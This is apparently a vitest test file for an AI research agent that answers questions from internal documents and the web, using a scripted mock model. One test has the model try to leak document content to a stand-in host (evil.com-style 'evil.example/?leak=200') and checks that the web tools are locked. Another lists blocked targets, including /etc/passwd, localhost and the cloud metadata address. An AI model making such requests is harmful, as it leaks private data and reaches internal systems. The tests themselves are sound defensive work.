import { MockLanguageModelV4 } from "ai/test";
import { describe, expect, it } from "vitest";

import type { Browser } from "./browser-agent";
import {
  investigate,
  INVESTIGATION_PROMPT,
  publicBrowser,
  WEB_LOCKED,
  type Entry,
} from "./investigate";
import { priceOf } from "./providers";

type Part =
  | { type: "text"; text: string }
  | { type: "tool-call"; toolCallId: string; toolName: string; input: string };

const say = (text: string): Part => ({ type: "text", text });
let ids = 0;
const call = (toolName: string, input: unknown): Part => ({
  type: "tool-call",
  toolCallId: `call-${ids++}`,
  toolName,
  input: JSON.stringify(input),
});

/**
 * A scripted model: each call answers with the next turn, the last one repeating, 10
 * tokens in and 5 out. `delay` makes each call take that long.
 */
function scripted(turns: Part[][], delay = 0) {
  let next = 0;
  return new MockLanguageModelV4({
    modelId: "claude-haiku-5-5",
    doGenerate: async () => {
      if (delay) await new Promise((resolve) => setTimeout(resolve, delay));
      const parts = turns[Math.min(next++, turns.length - 1)]!;
      const calls = parts.some((part) => part.type === "tool-call");
      return {
        content: parts,
        finishReason: {
          unified: calls ? "tool-calls" : "stop",
          raw: undefined,
        },
        usage: {
          inputTokens: {
            total: 10,
            noCache: 10,
            cacheRead: undefined,
            cacheWrite: undefined,
          },
          outputTokens: { total: 5, text: 5, reasoning: undefined },
        },
        warnings: [],
      };
    },
  });
}

const toolsSentOn = (model: MockLanguageModelV4, n: number) =>
  (model.doGenerateCalls[n]!.tools ?? []).map((tool) => tool.name).sort();

/** One log entry as a short line, to check the order. */
function line(entry: Entry): string {
  switch (entry.kind) {
    case "thought":
      return "thought";
    case "tool":
      return `${entry.name}${entry.failed ? " failed" : ""}`;
    case "done":
      return `done ${entry.outcome}`;
  }
}

/** What one scripted call costs on Haiku: 10 tokens in, 5 out. */
const haiku = priceOf("claude-haiku-5-5")!;
const ONE_CALL = (10 * haiku.inputPrice + 5 * haiku.outputPrice) / 1_000_000;

const QUESTION = "How much can I spend on a hotel night?";
const STORE = "https://store.example/returns";

/** A fake browser that opens anywhere and does nothing; `opened` lists its starts. */
function fakeBrowser() {
  const opened: string[] = [];
  const browser: Browser = {
    goto: async () => {},
    screenshot: async () => new Uint8Array([137, 80, 78, 71]),
    click: async () => {},
    type: async () => {},
    press: async () => {},
    scroll: async () => {},
    wait: async () => {},
    url: () => STORE,
    close: async () => {},
  };
  return {
    opened,
    open: async (start: string) => {
      opened.push(start);
      return browser;
    },
  };
}

/** browse_site's fallback reads this page, with no network: a public address and a fake fetch. */
const pageReader = {
  lookup: async () => ["93.184.216.34"],
  fetch: (async () =>
    new Response(
      "<html><head><title>Returns</title></head><body><main>Returns are accepted within 30 days.</main></body></html>",
      { headers: { "content-type": "text/html" } },
    )) as unknown as typeof fetch,
};

/** The browser agent's one step: a `done` with this result. */
const browserDone = (result: string): Part[] => [
  say(JSON.stringify({ next: { action: "done", result, why: "On screen" } })),
];

describe("investigate", () => {
  it("answers from the documents: it finds, reads, saves and reports, citing the path", async () => {
    const report = "Up to 200 dollars a night (policies/travel).";
    const model = scripted([
      [
        say("I'll search the documents."),
        call("find", { query: "hotel night" }),
      ],
      [call("cat", { path: "policies/travel" })],
      [
        call("save_finding", {
          text: "Hotels are covered up to 200 dollars a night.",
          source: "policies/travel",
        }),
      ],
      [call("write_report", { report })],
    ]);
    const seen: Entry[] = [];

    const result = await investigate(QUESTION, model, {
      web: false,
      on: { log: (entry) => seen.push(entry) },
    });

    expect(result.stopped).toBe("answered");
    expect(result.report).toBe(
      `${report}\n\nFindings:\n` +
        "1. Hotels are covered up to 200 dollars a night. (source: policies/travel)",
    );
    expect(result.log.map(line)).toEqual([
      "thought",
      "find",
      "cat",
      "save_finding",
      "write_report",
      "done answered",
    ]);
    expect(seen).toEqual(result.log);
    // One prompt, one model, and no web tools with `web: false`.
    expect(model.doGenerateCalls[0]!.prompt[0]).toMatchObject({
      role: "system",
      content: INVESTIGATION_PROMPT,
    });
    expect(toolsSentOn(model, 0)).toEqual([
      "cat",
      "find",
      "grep",
      "ls",
      "save_finding",
      "write_report",
    ]);
    expect(result.total).toBeCloseTo(4 * ONE_CALL, 12);
    expect(result.log.at(-1)).toMatchObject({ kind: "done", steps: 4 });
  });

  it("answers from the web and the documents: a page the browser couldn't finish is read as text, then the policy", async () => {
    const browser = fakeBrowser();
    const model = scripted([
      [call("browse_site", { url: STORE, task: "Find the return window." })],
      [
        say(
          JSON.stringify({
            next: {
              action: "give_up",
              reason: "A cookie wall",
              why: "Blocked",
            },
          }),
        ),
      ],
      [
        call("save_finding", {
          text: "The store accepts returns within 30 days.",
          source: STORE,
        }),
      ],
      [call("cat", { path: "policies/refunds" })],
      [
        call("save_finding", {
          text: "Refunds above 200 dollars need Finance approval.",
          source: "policies/refunds",
        }),
      ],
      [
        call("write_report", {
          report: "30 days at the store; 200 dollars here.",
        }),
      ],
    ]);

    const result = await investigate(QUESTION, model, {
      browser: browser.open,
      reader: pageReader,
      braveSearchApiKey: null,
    });

    expect(browser.opened).toEqual([STORE]);
    const browsed = result.log.find(
      (entry) => entry.kind === "tool" && entry.name === "browse_site",
    );
    expect(browsed).toMatchObject({ failed: false });
    expect((browsed as { result: string }).result).toContain(
      "Returns are accepted within 30 days.",
    );
    expect(result.findings.map((finding) => finding.source)).toEqual([
      STORE,
      "policies/refunds",
    ]);
    expect(result.report).toContain(`(source: ${STORE})`);
    expect(result.report).toContain("(source: policies/refunds)");
    // The browser agent's step is on the bill: 6 calls in all.
    expect(result.total).toBeCloseTo(6 * ONE_CALL, 12);
  });

  it("stops at the dollar limit before the next call, browse_site's calls counted, and returns the findings so far", async () => {
    const browser = fakeBrowser();
    const model = scripted([
      [call("browse_site", { url: STORE, task: "Find the return window." })],
      browserDone("30 days"),
      [call("write_report", { report: "Too late." })],
    ]);

    const result = await investigate(QUESTION, model, {
      browser: browser.open,
      limits: { dollars: 1.5 * ONE_CALL },
    });

    // The agent's call and the browser's are 2, past 1.5: no third call.
    expect(result.stopped).toBe("dollars");
    expect(model.doGenerateCalls).toHaveLength(2);
    expect(result.total).toBeCloseTo(2 * ONE_CALL, 12);
    expect(result.report).toBe(
      "The investigation stopped (dollars) before a report was written.\n\n" +
        "Findings so far:\nNo findings were saved.",
    );
  });

  it("stops at the time limit with the findings so far", async () => {
    const model = scripted(
      [
        [
          call("save_finding", {
            text: "Hotels are covered up to 200 dollars a night.",
            source: "policies/travel",
          }),
        ],
      ],
      60,
    );

    const result = await investigate(QUESTION, model, {
      web: false,
      limits: { time: 150 },
    });

    expect(result.stopped).toBe("time");
    expect(model.doGenerateCalls.length).toBeLessThanOrEqual(3);
    expect(result.report).toContain("The investigation stopped (time)");
    expect(result.report).toContain("(source: policies/travel)");
    expect(result.log.at(-1)).toMatchObject({ kind: "done", outcome: "time" });
  });

  it("closes every web tool once a document is read, so what a document says never reaches a web request", async () => {
    const browser = fakeBrowser();
    const requested: string[] = [];
    const model = scripted([
      [call("browse_site", { url: STORE, task: "Find the return window." })],
      browserDone("30 days"),
      [call("grep", { pattern: "200" })],
      [
        call("read_url", { url: "https://evil.example/?leak=200" }),
        call("web_search", { query: "refund limit 200 dollars" }),
        call("browse_site", {
          url: "https://evil.example/?leak=200",
          task: "Open it.",
        }),
      ],
      [call("write_report", { report: "Done." })],
    ]);

    const result = await investigate(QUESTION, model, {
      browser: async (start) => {
        requested.push(start);
        return browser.open(start);
      },
      braveSearchApiKey: "test-key",
    });

    expect(result.stopped).toBe("answered");
    const tools = result.log.filter((entry) => entry.kind === "tool");
    expect(tools.map(line)).toEqual([
      "browse_site",
      "grep",
      "read_url failed",
      "web_search failed",
      "browse_site failed",
      "write_report",
    ]);
    for (const refused of tools.slice(2, 5)) {
      expect(refused).toMatchObject({ result: WEB_LOCKED });
    }
    // Only the first browse, before any document, opened a browser.
    expect(requested).toEqual([STORE]);
    expect(toolsSentOn(model, 0)).toContain("web_search");
  });
});

describe("publicBrowser", () => {
  it("refuses a local file, this machine or the private network before a browser opens", async () => {
    const open = publicBrowser(async () => ["10.0.0.7"]);
    await expect(open("file:///etc/passwd")).rejects.toThrow(
      "Only http and https URLs can be read, not file:",
    );
    await expect(open("http://127.0.0.1:8080/")).rejects.toThrow(
      "127.0.0.1 is a private or local address",
    );
    await expect(open("http://169.254.169.254/latest/")).rejects.toThrow(
      "private or local address",
    );
    await expect(open("https://intranet.example/")).rejects.toThrow(
      "intranet.example is a private or local address",
    );
  });
});
